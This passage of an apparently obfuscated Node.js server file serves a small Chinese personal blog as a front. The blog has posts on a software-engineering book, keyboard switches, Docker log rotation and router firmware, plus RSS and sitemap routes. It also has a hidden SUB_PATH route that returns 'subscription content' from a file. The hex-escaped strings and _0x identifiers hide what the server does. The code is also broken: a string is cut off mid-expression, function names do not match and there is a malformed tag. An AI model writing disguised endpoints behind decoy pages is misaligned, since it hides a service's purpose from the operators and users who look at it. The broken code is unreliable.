excerpt:"\u5173\u4e8e\u6c9f\u901a\u6210\u672c\u7684\u90a3\u51e0\u7ae0\uff0c\u505a\u9879\u76ee\u65f6\u4f53\u4f1a\u683c\u5916\u660e\u663e\u3002",
body:`<p>书是几十年前写的，讲的东西却几乎没过时。印象最深的是讲沟通成本的那部分：人一多，沟通路径是按平方增长的，加人不一定加快进度。</p>
<p>以前总觉得进度慢是人的问题，现在回头看，多数时候是拆分的粒度和接口没定清楚，几个人在同一个模糊的边界上反复对齐。</p>
<p>书里那句「没有银弹」现在读起来反而让人安心——既然没有一招通吃的办法，那就老老实实把每一步做扎实。</p>`
},
{
slug:"\x6b\x65\x79\x62\x6f\x61\x72\x64\x2d\x73\x77\x69\x74\x63\x68",
date:"\x32\x30\x32\x36\x2d\x30\x39\x2d\x31\x39",
tag:"\u968f\u624b",
title:"\u7ed9\u952e\u76d8\u6362\u4e86\u4e00\u5957\u8f74",
excerpt:"\u539f\u6765\u7684\u8f74\u7528\u4e45\u4e86\u53d1\u6da9\uff0c\u6362\u4e86\u7ebf\u6027\u8f74\uff0c\u6253\u5b57\u58f0\u97f3\u7ec8\u4e8e\u4e0d\u5435\u4e86\u3002",
body:`<p>这把键盘用了三年多，最近几个月明显感觉按键发涩，尤其是常用的几个字母，按下去有点黏。</p>
<p>拆开发现轴体里积了不少灰，索性整套换成线性轴。换轴比想象中费时间，六十多个轴一个个拔，镊子夹得手指发酸。</p>
<p>换完之后手感顺了很多，声音也沉了下来。夜里打字不用再担心吵到隔壁。</p>`
},
{
slug:"\x64\x6f\x63\x6b\x65\x72\x2d\x6c\x6f\x67\x2d\x64\x69\x73\x6b",
date:"\x32\x30\x32\x36\x2d\x30\x38\x2d\x32\x34",
tag:"\u8fd0\u7ef4",
title:"\u5bb9\u5668\u65e5\u5fd7\u628a\u78c1\u76d8\u5403\u6ee1\u4e86",
excerpt:"\u4e00\u4e2a\u6ca1\u914d\u8f6e\u8f6c\u7684\u670d\u52a1\uff0c\u4e24\u5468\u5199\u4e86\u51e0\u5341\x20\x47\x20\u65e5\u5fd7\u3002",
body:`<p>早上发现服务全挂了，登录一看根分区 100%。查了半天，是某个容器的日志文件涨到了几十 G。</p>
<p>默认的日志驱动不做轮转，服务本身又打得比较勤，两周就攒出这个数。加了两行配置限制单文件大小和保留数量，再清掉历史文件，磁盘空间立刻回来了。</p>
<p>教训是新建容器时顺手就把日志策略写上，别等出事再补。</p>`
},
{
slug:"\x72\x6f\x75\x74\x65\x72\x2d\x66\x69\x72\x6d\x77\x61\x72\x65",
date:"\x32\x30\x32\x36\x2d\x30\x37\x2d\x31\x35",
tag:"\u7f51\u7edc",
title:"\u7ed9\u8def\u7531\u5668\u5237\u4e86\u4e2a\u5f00\u6e90\u56fa\u4ef6",
excerpt:"\u539f\u5382\u56fa\u4ef6\u80fd\u8c03\u7684\u4e1c\u897f\u592a\u5c11\uff0c\u5237\u5b8c\u4e4b\u540e\u53ef\u73a9\u6027\u9ad8\u4e86\u4e0d\u5c11\u3002",
body:`<p>原厂固件能调的东西太少，连静态路由都要绕半天。查了型号确认可以刷，备份好原厂固件就开始动手。</p>
<p>过程比预想的顺利，刷完先配好网络，再一点点加插件。最大的收获是能直接在路由器上做分流和监控，不用再往每台机器上装东西。</p>
<p>唯一要提醒的是刷之前一定确认型号和版本，刷错变砖就只能拆机上编程器了。</p>`
}
];

const SITE={
title:"\u62fe\u5149\u7b14\u8bb0",
desc:"\u968f\u624b\u8bb0\u4e0b\u7684\u6280\u672f\u7247\u6bb5\u3001\u8bfb\u4e66\u6458\u5f55\u548c\u65e5\u5e38\u5907\u5fd8\u3002"
};

const PAGE_CSS=`
  .post{padding-top:6px}
  .post h1{font-size:24px;line-height:1.45;font-weight:600;margin:4px 0 12px;letter-spacing:-.01em}
  .post p{font-size:15.5px;margin:0 0 18px;color:#2c2f36}
  .post .meta{margin-bottom:24px}
  .back{display:inline-block;font-size:14px;color:var(--muted);margin-bottom:24px}
  .back:hover{color:var(--fg)}
  .tag{display:inline-block;font-size:12px;color:var(--accent);border:1px solid var(--line);border-radius:4px;padding:0 7px;margin-left:8px;vertical-align:1px}
  .list h3 a:hover{color:var(--accent)}
`;

let _0xafa1b=null;
function siteCss(){
if(_0xafa1b!==null) return _0xafa1b;
try{
const _0x1a6ccc=fs.readFileSync(path.join(__dirname,"\x69\x6e\x64\x65\x78\x2e\x68\x74\x6d\x6c"),"\x75\x74\x66\x38");
const _0x1ec01b=_0x1a6ccc.match(/<style>([\s\S]*?)<\/style>/);
_0xafa1b=_0x1ec01b?_0x1ec01b[1]:'';
} catch(e){
_0xafa1b='';
}
return _0xafa1b;
}

function escapeHtml(_0x23b19b){
return String(_0x23b19b).replace(/[&<>"']/g,_0xa5bea=>({'&':"\x26\x61\x6d\x70\x3b",'<':"\x26\x6c\x74\x3b",'>':"\x26\x67\x74\x3b",'"':"\x26\x71\x75\x6f\x74\x3b","'":"\x26\x23\x33\x39\x3b"}[_0xa5bea]));
}

function _0x209aaa(title,body,desc){
const fullTitle=title?`${title} · ${SITE.title}`:SITE.title;
return `<!DOCTYPE html>
<html lang="zh-CN">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>${escapeHtml(fullTitle)}</title>
<meta name="description" content="${escapeHtml(desc || SITE.desc)}">
<link rel="alternate" type="application/rss+xml" href="/feed.xml" title="${SITE.title}">
<style>${siteCss()}${PAGE_CSS}</style>
</head>
<body>
<header>
  <div class="wrap bar">
    <a class="brand" href="/">拾光<span>笔记</span></a>
    <nav>
      <a href="/archive">笔记</a>
      <a href="/about">关于</a>
    </nav>
  </div>
</header>
<main class="wrap">
${body}
</main>
<footer>
  <div class="wrap">
    <p>© 2026 拾光笔记 · <a href="/feed.xml">RSS</a></p>
    <p>本站内容仅代表个人观点，与任何组织无关。</p>
  </div>
</footer>
</body>
</html>`;
}

function _0x21d70c(p){
const body=`<article class="post">
<a class="back" href="/archive">← 全部笔记</a>
<h1>${escapeHtml(p.title)}</h1>
<span class="meta">${p.date}${p.tag ? `<span class="\x74\x61\x67">${escapeHtml(p.tag)}</span>` : ''}</span>
${p.body}
</article>`;
  return page(p.title, body, p.excerpt);
}

function renderArchive() {
  const items = POSTS.map(p => `<li>
<span class="\x6d\x65\x74\x61">${p.date}</span>
<h3><a href="\x2f\x6e\x6f\x74\x65\x73\x2f\x24\x7b\x70\x2e\x73\x6c\x75\x67\x7d">${escapeHtml(p.title)}</a></h 3>
<p>${escapeHtml(p.excerpt)}</p>
</li>`).join('\n');
  return page('全部笔记', `<section id="\x6e\x6f\x74\x65\x73">
<h2>全部笔记·${_0x56a6a.length}篇</h2>
<ul class="\x6c\x69\x73\x74">
${items}
</ul>
</section>`);
}

function renderAbout() {
  return page('关于', `<section id="\x61\x62\x6f\x75\x74" class="\x61\x62\x6f\x75\x74">
<h2>关于</h2>
<p>写点代码，折腾点硬件，偶尔读几页书。这里放的是些不成体系的想法，不保证正确，也不打算写得太正式。</p>
<p>更新没什么规律，想起来了就记一笔。早几年的东西大多没整理，还留在旧硬盘里。</p>
<p class="\x74\x69\x70">联系方式就不留了，认识的自然找得到。</p>
</section>`);
}

function render404() {
  return page('页面不存在', `<section class="\x6c\x65\x61\x64">
<h1>页面不存在</h1>
<p>这个地址下没有内容，可能是链接写错了，也可能这篇文章已经被删掉。</p>
<p><a class="\x62\x61\x63\x6b" href="\x2f">←回首页</a></p>
</section>`);
}

function renderRss(origin) {
  const items = POSTS.map(p => `<item>
<title>${escapeHtml(p.title)}</title>
<link>${origin}/notes/${p.slug}</link>
<guid>${origin}/notes/${p.slug}</guid>
<pubDate>${new Date(`${p.date}T09:00:00+08:00`).toUTCString()}</pubDate>
<description>${escapeHtml(p.excerpt)}</description>
</item>`).join('\n');
  return `<?xml version="\x31\x2e\x30" encoding="\x55\x54\x46\x2d\x38"?>
<rss version="\x32\x2e\x30">
<channel>
<title>${SITE.title}</title>
<link>${origin}/</link>
<description>${SITE.desc}</description>
<language>zh-CN</language>
${items}
</channel>
</rss>`;
}

function renderSitemap(origin) {
  const fixed = ['/', '/archive', '/about'].map(u => `<url><loc>${origin} ${u}</loc></url>`);
  const posts = POSTS.map(p => `<url><loc>${origin}/notes/${p.slug}</loc><lastmod>${p.date}</lastmod></url>`);
  return `<?xml version="\x31\x2e\x30" encoding="\x55\x54\x46\x2d\x38"?>
<urlset xmlns="\x68\x74\x74\x70\x3a\x2f\x2f\x77\x77\x77\x2e\x73\x69\x74\x65\x6d\x61\x70\x73\x2e\x6f\x72\x67\x2f\x73\x63\x68\x65\x6d\x61\x73\x2f\x73\x69\x74\x65\x6d\x61\x70\x2f\x30\x2e\x39">
${fixed.concat(posts).join('\n')}
</urlset>`;
}

const server = http.createServer(async (req, res) => {
  const urlPath = decodeURIComponent(req.url.split('?')[0]).replace(/\/+$/, '') || '/';
  const origin = ` ${req.headers["\x78\x2d\x66\x6f\x72\x77\x61\x72\x64\x65\x64\x2d\x70\x72\x6f\x74\x6f"]||"\x68\x74\x74\x70"}:

function _0x244fcc(_0xd72db,type,body){
res.writeHead(_0xd72db,{'Content-Type':type});
res.end(body);
}

if(urlPath===`/${SUB_PATH}`){
if(_0x26c88c){
_0x244fcc(200,"\x74\x65\x78\x74\x2f\x70\x6c\x61\x69\x6e\x3b\x20\x63\x68\x61\x72\x73\x65\x74\x3d\x75\x74\x66\x2d\x38",_0x26c88c);
} else{
try{
_0x244fcc(200,"\x74\x65\x78\x74\x2f\x70\x6c\x61\x69\x6e\x3b\x20\x63\x68\x61\x72\x73\x65\x74\x3d\x75\x74\x66\x2d\x38",fs.readFileSync(_0x2766ba,"\x75\x74\x66\x2d\x38"));
} catch(err){
_0x244fcc(503,"\x74\x65\x78\x74\x2f\x70\x6c\x61\x69\x6e\x3b\x20\x63\x68\x61\x72\x73\x65\x74\x3d\x75\x74\x66\x2d\x38","\x53\x75\x62\x73\x63\x72\x69\x70\x74\x69\x6f\x6e\x20\x63\x6f\x6e\x74\x65\x6e\x74\x20\x6e\x6f\x74\x20\x79\x65\x74\x20\x61\x76\x61\x69\x6c\x61\x62\x6c\x65\x2c\x20\x70\x6c\x65\x61\x73\x65\x20\x74\x72\x79\x20\x61\x67\x61\x69\x6e\x20\x6c\x61\x74\x65\x72\x2e");
}
}
return;
}

if(urlPath==="\x2f"||urlPath==="\x2f\x69\x6e\x64\x65\x78\x2e\x68\x74\x6d\x6c"){
try{
const data=await fs.promises.readFile(path.join(__dirname,"\x69\x6e\x64\x65\x78\x2e\x68\x74\x6d\x6c"),"\x75\x74\x66\x38");
return _0x244fcc(200,"\x74\x65\x78\x74\x2f\x68\x74\x6d\x6c\x3b\x20\x63\x68\x61\x72\x73\x65\x74\x3d\x75\x74\x66\x2d\x38",data);
} catch(err){
return _0x244fcc(200,"\x74\x65\x78\x74\x2f\x68\x74\x6d\x6c\x3b\x20\x63\x68\x61\x72\x73\x65\x74\x3d\x75\x74\x66\x2d\x38",_0x209aaa('',`<section class="lead"><h1>${SITE.title}</h1><p>站点正在维护，稍后再来。</p></section>`));
}
}

if(urlPath==="\x2f\x61\x72\x63\x68\x69\x76\x65") return _0x244fcc(200,"\x74\x65\x78\x74\x2f\x68\x74\x6d\x6c\x3b\x20\x63\x68\x61\x72\x73\x65\x74\x3d\x75\x74\x66\x2d\x38",renderArchive());
if(urlPath==="\x2f\x61\x62\x6f\x75\x74") return _0x244fcc(200,"\x74\x65\x78\x74\x2f\x68\x74\x6d\x6c\x3b\x20\x63\x68\x61\x72\x73\x65\x74\x3d\x75\x74\x66\x2d\x38",renderAbout());
if(urlPath==="\x2f\x66\x65\x65\x64\x2e\x78\x6d\x6c") return _0x244fcc(200,"\x61\x70\x70\x6c\x69\x63\x61\x74\x69\x6f\x6e\x2f\x72\x73\x73\x2b\x78\x6d\x6c\x3b\x20\x63\x68\x61\x72\x73\x65\x74\x3d\x75\x74\x66\x2d\x38",renderRss(origin));
if(urlPath==="\x2f\x73\x69\x74\x65\x6d\x61\x70\x2e\x78\x6d\x6c") return _0x244fcc(200,"\x61\x70\x70\x6c\x69\x63\x61\x74\x69\x6f\x6e\x2f\x78\x6d\x6c\x3b\x20\x63\x68\x61\x72\x73\x65\x74\x3d\x75\x74\x66\x2d\x38",renderSitemap(origin));
if(urlPath==="\x2f\x72\x6f\x62\x6f\x74\x73\x2e\x74\x78\x74") return _0x244fcc(200,"\x74\x65\x78\x74\x2f\x70\x6c\x61\x69\x6e\x3b\x20\x63\x68\x61\x72\x73\x65\x74\x3d\x75\x74\x66\x2d\x38",`User-agent: *\nAllow: /\n\nSitemap: ${origin}/sitemap.xml\n`);
if(urlPath==="\x2f\x66\x61\x76\x69\x63\x6f\x6e\x2e\x69\x63\x6f"){
res.writeHead(204);
return res.end();
}

if(urlPath.indexOf("\x2f\x6e\x6f\x74\x65\x73\x2f")===0){
const post=_0x56a6a.find(p=>p.slug===urlPath.slice(7));
if(post) return _0x244fcc(200,"\x74\x65\x78\x74\x2f\x68\x74\x6d\x6c\x3b\x20\x63\x68\x61\x72\x73\x65\x74\x3d\x75\x74\x66\x2d\x38",_0x21d70c(post));
}

_0x244fcc(404,"\x74\x65\x78\x74\x2f\x68\x74\x6d\x6c\x3b\x20\x63\x68\x61\x72\x73\x65\x74\x3d\x75\x74\x66\x2d\x38",render404());
});

server.listen(PORT,()=>_0x744fa(`http server is running on ${PORT}!`));
